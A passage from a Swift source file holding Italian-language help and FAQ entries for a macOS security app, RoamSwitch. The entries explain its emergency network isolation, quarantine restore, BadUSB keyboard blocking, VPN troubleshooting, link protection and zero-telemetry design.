                summary: "L'Air-Gap di emergenza o il Blocco massimo di RoamSwitch potrebbero star fermando il traffico. Come trovare la causa e rilasciarlo.",
                details: """
                • Verifica: cerca una finestra di emergenza, e controlla la cronologia notifiche per avvisi come DIFESA AUTOMATICA CRITICA, XProtect, spoofing ARP, o esecuzione di comandi sospetti. Anche il Wi-Fi potrebbe essere stato disattivato.
                • Rilascia: usa il pulsante di rilascio nella finestra di emergenza o nella notifica. Rete e Wi-Fi tornano attivi.
                • Ripristino automatico: per i trigger a bassa affidabilità (come ClickFix), la rete di sicurezza dell'helper ripristina la rete entro 10 minuti anche senza rilascio. Per quelli ad alta affidabilità (file esca del ransomware, rilevamento XProtect) la rete non si riapre da sola: dopo fino a 1 ora passa alla modalità ridotta finché non rilasci dalla finestra di emergenza o dalla notifica. Vale anche dopo la chiusura, un crash o un riavvio.
                • Subito dopo l'avvio: il traffico può essere limitato dalla porta di avvio fino a 90 secondi.
                • Altre cause: il Blocco massimo blocca il traffico in entrata ma non impedisce il normale uso in uscita come la navigazione web. Controlla anche il kill switch della VPN (mentre il tunnel è giù), il resolver della Protezione dalle minacce DNS, e i blocchi della Protezione link.
                """,
                recommendation: "Quando il contenimento si attiva, leggi la notifica che lo ha scatenato e rilascialo una volta confermato che è sicuro. Se una protezione si attiva spesso per errore, puoi disattivarla singolarmente dal menu."
            ),
            LocalizedEntry(
                id: "faq_quarantine_false_positive",
                title: "Ripristinare un download messo in quarantena per errore",
                summary: "Come ripristinare un tuo script o binario di sviluppo messo in quarantena come falso positivo, ed escluderlo dalle scansioni.",
                details: """
                1. Apri «Protezione malware» → «📦 Gestisci file in quarantena…».
                2. Seleziona il file tra quelli in quarantena (vengono mostrati il percorso originale, il nome della minaccia e il momento della quarantena).
                3. Per un falso positivo certo, premi «Escludi e ripristina»: torna alla posizione originale e quel percorso viene escluso dalle future scansioni. Per ripristinarlo una sola volta, premi «Ripristina».
                4. Per annullare un'esclusione, premi «Rimuovi esclusione» nell'elenco «Percorsi esclusi dalle scansioni», nella stessa finestra.
                5. Per smettere di monitorare un'intera cartella, modifica «⚙️ Gestisci cartelle monitorate…» sotto Protezione Web ed e-mail.
                """,
                recommendation: "Se non puoi essere certo che un file sia sicuro, non ripristinarlo; scegli Elimina definitivamente."
            ),
            LocalizedEntry(
                id: "faq_eicar_test",
                title: "Ho posizionato un file di test EICAR ma non ho ricevuto alcuna notifica",
                summary: "È intenzionale. La firma di test EICAR è un test innocuo, quindi non appare alcun banner e nulla viene messo in quarantena. Il rilevamento viene registrato nella cronologia notifiche.",
                details: """
                • Come confermarlo: controlla in «Audit sicurezza Mac» → «🔔 Cronologia notifiche…» la presenza di «🧪 Firma di test EICAR rilevata (innocua)».
                • Il file: resta dove si trova.
                • Per testare il percorso di avviso reale: usa le simulazioni in fondo a «Protezione malware» («Simulazione difesa ransomware», «Simulazione Air-Gap collegata al rilevamento malware», «Simulazione di rilevamento rischi Docker»).
                """,
                recommendation: "Elimina il file EICAR una volta terminati i test."
            ),
            LocalizedEntry(
                id: "faq_dev_server_blocked",
                title: "Il mio server di sviluppo o la mia app di ricezione LAN non è raggiungibile da altri dispositivi",
                summary: "Il blocco automatico delle porte di ascolto sconosciute potrebbe star bloccando un programma che ha appena iniziato a esporre una porta. Resta raggiungibile dal Mac stesso.",
                details: """
                • Verifica: cerca nella cronologia notifiche «Porta di ascolto sconosciuta bloccata automaticamente».
                • Consenti: usa il pulsante «Consenti» della notifica, oppure «Porte esposte pubblicamente» → la porta → la schermata di audit delle porte. Consentirla si applica in modo permanente, per eseguibile.
                • Rispetto all'isolamento manuale: una porta che hai isolato tu stesso con «Isola porta» viene ripristinata con «Rimuovi isolamento» nella schermata di audit delle porte.
                • Livello di protezione: su una rete con Blocco massimo, il firewall blocca completamente le connessioni in entrata. Per consentire l'accesso dalla LAN, registra quella rete e impostala su Protezione standard o Attendibile.
                """,
                recommendation: "Consenti una volta le app di ricezione LAN che usi regolarmente, come LocalSend o Syncthing, e non verranno più bloccate."
            ),
            LocalizedEntry(
                id: "faq_link_guard_false_block",
                title: "La Protezione link blocca un sito legittimo / mantiene una connessione in attesa",
                summary: "Cosa fare quando la Protezione link blocca un sito per errore o lo mantiene in attesa in modalità Avviso.",
                details: """
                • Consenti temporaneamente: «Consenti una volta (5 min)» sulla notifica di blocco, oppure «Consenti» nel pannello di avviso. Entrambi durano 5 minuti.
                • Scelta ricordata: viene ricordato solo «Blocca» nel pannello di avviso. «Consenti» dura 5 minuti.
                • Una connessione in attesa si è bloccata da sola: la modalità Avviso blocca se non c'è risposta entro circa 8 secondi (fallisce in modo chiuso). Questo risultato non viene memorizzato nella cache, quindi ricaricare la pagina chiederà di nuovo.
                • Non vedi la notifica: con lo stile di notifica a banner, i pulsanti possono restare nascosti, quindi appare anche un pannello in primo piano. Durante la modalità Non disturbare, controlla la cronologia notifiche.
                • Disattiva temporaneamente: passa la modalità a «Disattivata». «Chiedi prima (blocca senza risposta)» trattiene comunque le connessioni corrispondenti, quindi non disattiva la funzione.
                """,
                recommendation: "Se uno strumento di lavoro viene bloccato ripetutamente, controlla che il dominio non presenti errori di battitura o somiglianze sospette prima di consentirlo."
            ),
            LocalizedEntry(
                id: "faq_keyboard_blocked",
                title: "La mia tastiera esterna non scrive (protezione BadUSB)",
                summary: "La protezione fisica della porta da BadUSB sta bloccando l'input di una tastiera non presente nella lista consentiti finché non la approvi.",
                details: """
                • Approva: fai clic su «Fidati e consenti» nella finestra «⚠️ Rilevato dispositivo USB / tastiera sconosciuto» (usa la tastiera integrata o il trackpad).
                • Non trovi la finestra: scollega e ricollega il dispositivo per farla riapparire.
                • Dock e switch KVM: sono coperti anche i dispositivi con funzione tastiera integrata. Consentili se sono tuoi.
                • Permesso Accessibilità: il blocco alternativo usato quando il dispositivo non può essere acquisito in modo esclusivo dipende dal permesso Accessibilità.
                • Revoca: rimuovila in «Impostazioni protezione USB / BadUSB…».
                """,
                recommendation: "Non consentire un dispositivo che ha attivato l'avviso di digitazione scriptata; scollegalo."
            ),
            LocalizedEntry(
                id: "faq_vpn_troubleshooting",
                title: "Il tunnel VPN non si connette / non passa traffico",
                summary: "Cosa controllare quando il backend WireGuard o Tailscale non funziona.",
                details: """
                • WireGuard: conferma che `brew install wireguard-tools` sia installato e che sia stata importata una `.conf`. Se lo stato mostra «🟡 Nessuna risposta (ultimo handshake …)», controlla il server VPN e le chiavi e l'endpoint della configurazione. Il kill switch è attivo, quindi nulla passa finché il tunnel non è stabilito.
                • Tailscale: conferma che la CLI sia installata e con accesso effettuato (altrimenti il menu della VPN mostra il motivo e cosa fare) e che sia selezionato un exit node. Se compare «🟡 Il nodo di uscita selezionato è offline», scegline un altro.
                • Tailscale dall'App Store: l'exit node non può essere impostato dall'esterno dell'app, scegli invece nell'app Tailscale.
                • Kill switch di Tailscale: su alcune reti può interferire con la connettività di Tailscale stessa; disattivalo se non riesci a connetterti.
                • La disconnessione automatica sulle reti attendibili è un comportamento previsto.
                """,
                recommendation: "Inizia dalla riga di stato nel menu: l'handshake per WireGuard, lo stato dell'exit node per Tailscale."
            ),
            LocalizedEntry(
                id: "faq_log_audit_repeated_alerts",
                title: "Le notifiche dell'audit dei log continuano ad arrivare",
                summary: "Le notifiche dello stesso tipo continuano perché continuano le righe di quel tipo. Le anomalie statistiche di cui non si può stabilire il tipo non vengono notificate.",
                details: """
                • Quando un tipo continua: la riga sulla frequenza passata mostra la differenza rispetto al solito. La frequenza passata si apprende in 3 controlli.
                • Cosa non viene notificato: i nuovi schemi e i picchi di frequenza di cui non si può stabilire il tipo. Compaiono nella cronologia notifiche come «Audit dei registri: nuovi schemi non classificati: N».
                • Cause comuni: password di sudo o di accesso digitate male, tentativi di password via SSH dall'esterno, arresti anomali di app dopo un aggiornamento.
                • Per fermarlo: disattiva «Controllo periodico dei log (Pro)» nel menu (l'audit manuale resta disponibile).
                """,
                recommendation: "Se gli errori di accesso SSH continuano e non ti serve l'accesso remoto, disattivalo in Impostazioni di Sistema > Generali > Condivisione."
            ),
            LocalizedEntry(
                id: "faq_zero_telemetry",
                title: "Design della privacy Zero Telemetry",
                summary: "RoamSwitch e il suo server MCP non inviano mai risultati di audit, URL, informazioni sulle porte, log o contenuti di file a server esterni. L'unico traffico di rete sono le eccezioni esplicite seguenti.",
                details: """
                • Completamente locale: l'audit di sicurezza, il monitoraggio delle porte, l'analisi dei link, l'audit dei segreti, l'audit dei log, la scansione antivirus e la comunicazione MCP restano tutti sul dispositivo.
                • Eccezioni:
                  - L'attivazione e la disattivazione della licenza (solo quando agisci tu) e l'apertura della pagina di acquisto
                  - I controlli di aggiornamento dell'app (Sparkle)
                  - Gli aggiornamenti delle definizioni ClamAV (`freshclam`)
                  - La verifica manuale dei link (solo quando la si avvia: una richiesta HEAD all'URL inserito e alle destinazioni dei suoi reindirizzamenti; per un indirizzo e-mail, anche interrogazioni DNS dei record MX, SPF e DMARC del dominio; nulla viene inviato a un'API di analisi né allo sviluppatore)
                  - Lo strumento MCP `audit_url_safety`, solo se attivi i suoi controlli di rete nella finestra di controllo dei link (disattivato per impostazione predefinita): le stesse richieste HEAD e interrogazioni DNS del controllo manuale, per i link consegnati da un'IA, mai verso un indirizzo interno
                  - Una richiesta HEAD a un servizio di accorciamento quando si apre un link breve (22 nomi) con «Controllare un link prima di aprirlo» (Pro, disattivato per impostazione predefinita): legge solo la destinazione, non si collega mai a quella pagina, non registra né l’URL né la destinazione e non invia nulla allo sviluppatore
                  - I download dell'elenco delle minacce della Protezione link, delle mappe CVE dei pacchetti, e delle mappe CVE delle vulnerabilità (l'elenco ogni giorno, le mappe circa una volta a settimana; solo in ricezione, verificate tramite firma, senza inviare identificatori; l'aggiornamento automatico della Protezione link può essere disattivato)
                  - Il traffico normale verso i provider VPN e DNS sicuro che configuri
                  - Le sonde non distruttive della verifica attiva delle vulnerabilità verso 127.0.0.1 (questo stesso Mac)
                  - La verifica delle firme npm (opt-in, solo Pro) contatta registry.npmjs.org quando viene eseguita
                • Non esiste da nessuna parte nel codice telemetria o raccolta di utilizzo. Anche il promemoria di approvazione dell'helper funziona solo grazie a un contatore sul dispositivo.
                • Controllo dei dati scaricati: il feed delle minacce, le mappe CVE e le regole web vengono usati solo dopo la verifica del loro manifest firmato. Non si usa un manifest datato più di 60 giorni fa o più di un giorno nel futuro, né una versione più vecchia di quella installata. La chiave di firma si può cambiare e revocare tramite il manifest, e una firma con una chiave revocata o scaduta non viene accettata. L'helper privilegiato ricontrolla l'elenco dei link con il proprio stato. Questi controlli non inviano nulla.
                """,
                recommendation: "È sicuro da usare in ambienti aziendali altamente riservati e configurazioni di sviluppo personali senza preoccuparsi di fughe di dati."
            ),
            LocalizedEntry(
                id: "feat_diagnostic_statuses",
                title: "Stati delle voci della diagnosi (superata, non superata, non conclusiva, non applicabile) e significato del punteggio",
                summary: "Ogni voce della diagnosi di sicurezza è superata, non superata (da correggere), non conclusiva o non applicabile. Le voci non conclusive e non applicabili non contano né come superate né come non superate e non entrano nel punteggio. Il punteggio è la quota di voci superate tra quelle che è stato possibile giudicare.",
                details: """
                • Superata significa che lo standard è rispettato; non superata significa che non lo è, con un consiglio di miglioramento.
                • Non conclusiva significa che su questo Mac non è stato possibile dare un giudizio affidabile; non è un fallimento. Il motivo è dato da un codice indipendente dalla lingua (`inconclusiveReason` in get_security_report, `reason` in verify_security_findings). helper_unavailable: l'helper privilegiato non è connesso, quindi una voce che richiede root, come l'audit di sudoers, non può essere letta. location_unavailable: la lettura del Wi-Fi richiede l'autorizzazione di localizzazione. gateway_unknown e no_baseline: il controllo ARP non ha un gateway predefinito o una base attendibile con cui confrontare. tool_failed: un comando usato per il controllo è fallito (l'elenco delle porte aperte, per esempio). not_verifiable: l'impostazione non ha la forma standard e non si può dire se sia attiva o disattiva (una configurazione SIP personalizzata, per esempio). not_measured: non ancora misurato.
                • Non applicabile significa che la voce non si applica in questa situazione (una protezione disattivata di proposito su una rete attendibile, per esempio).
                • Punteggio = voci superate ÷ voci giudicate (superate + non superate), più le protezioni che attiva il preset delle impostazioni. Le voci non leggibili non compaiono nel punteggio: riduca prima le voci non conclusive e poi legga il punteggio.
                """,
                recommendation: "Elimini la causa indicata dal codice del motivo: connetta l'helper privilegiato, conceda a RoamSwitch l'autorizzazione di localizzazione per leggere il Wi-Fi e poi aggiorni la diagnosi. Con MCP, passi checkIds a verify_security_findings per rivalutare solo quelle voci."
            ),
            LocalizedEntry(
                id: "feat_open_url_check",
                title: "Controllo prima dell'apertura di un link (cambia il browser web predefinito) (Pro)",
                summary: "Un link cliccato in qualsiasi app (posta, PDF, chat) viene controllato con l'URL completo, percorso e query inclusi, prima che il browser lo apra. Solo un link sospetto mostra prima una finestra; gli altri vanno subito al browser che era predefinito. Disattivato per impostazione predefinita.",
                details: """
                • Attivandolo, RoamSwitch diventa il browser web predefinito (macOS chiede conferma). Il browser precedente viene ricordato e ripristinato alla disattivazione.
                • L'analisi è quella del verificatore manuale dei link (l'elenco delle minacce di questo Mac, un sosia di un marchio noto, un sottodominio ingannevole, un dominio di primo livello rischioso). Con gli stessi verdetti della protezione link (consenti, avvisa, blocca), solo un link da avvisare o bloccare mostra una finestra. La risposta predefinita è «Non aprire».
                • Senza Pro (una licenza scaduta, per esempio) non viene chiesto nulla e ogni link passa al browser precedente.
                • Un link in cui l’analisi non trova nulla viene confrontato anche con l’elenco dei percorsi su questo Mac (URL completi di pagine di phishing). Il confronto legge solo un file locale.
                • Per un link breve (22 nomi) una richiesta HEAD al servizio di accorciamento legge la destinazione, e viene valutata quella pagina. Se è segnalata, il primo motivo nella finestra ne indica l’host. Se la destinazione non è nota (offline, un servizio che non risponde con un reindirizzamento), il link breve viene valutato come prima.
                • Il testo di una mail non viene letto, e un link che un’app apre nel proprio browser integrato non è visibile. L’unica connessione è quella richiesta HEAD al servizio di accorciamento per un link breve: non si collega mai alla pagina di destinazione, non registra né l’URL né la destinazione e non invia nulla allo sviluppatore. Gli altri link non causano alcuna connessione.
                """,
                recommendation: "Attivalo o disattivalo con «Controllare un link prima di aprirlo (Pro)…» nel menu «Protezione malware». Puoi anche scegliere tu il browser web predefinito in Impostazioni di Sistema > Scrivania e Dock. Un preset non cambia questa impostazione da solo."
            ),
        ]
    }
}
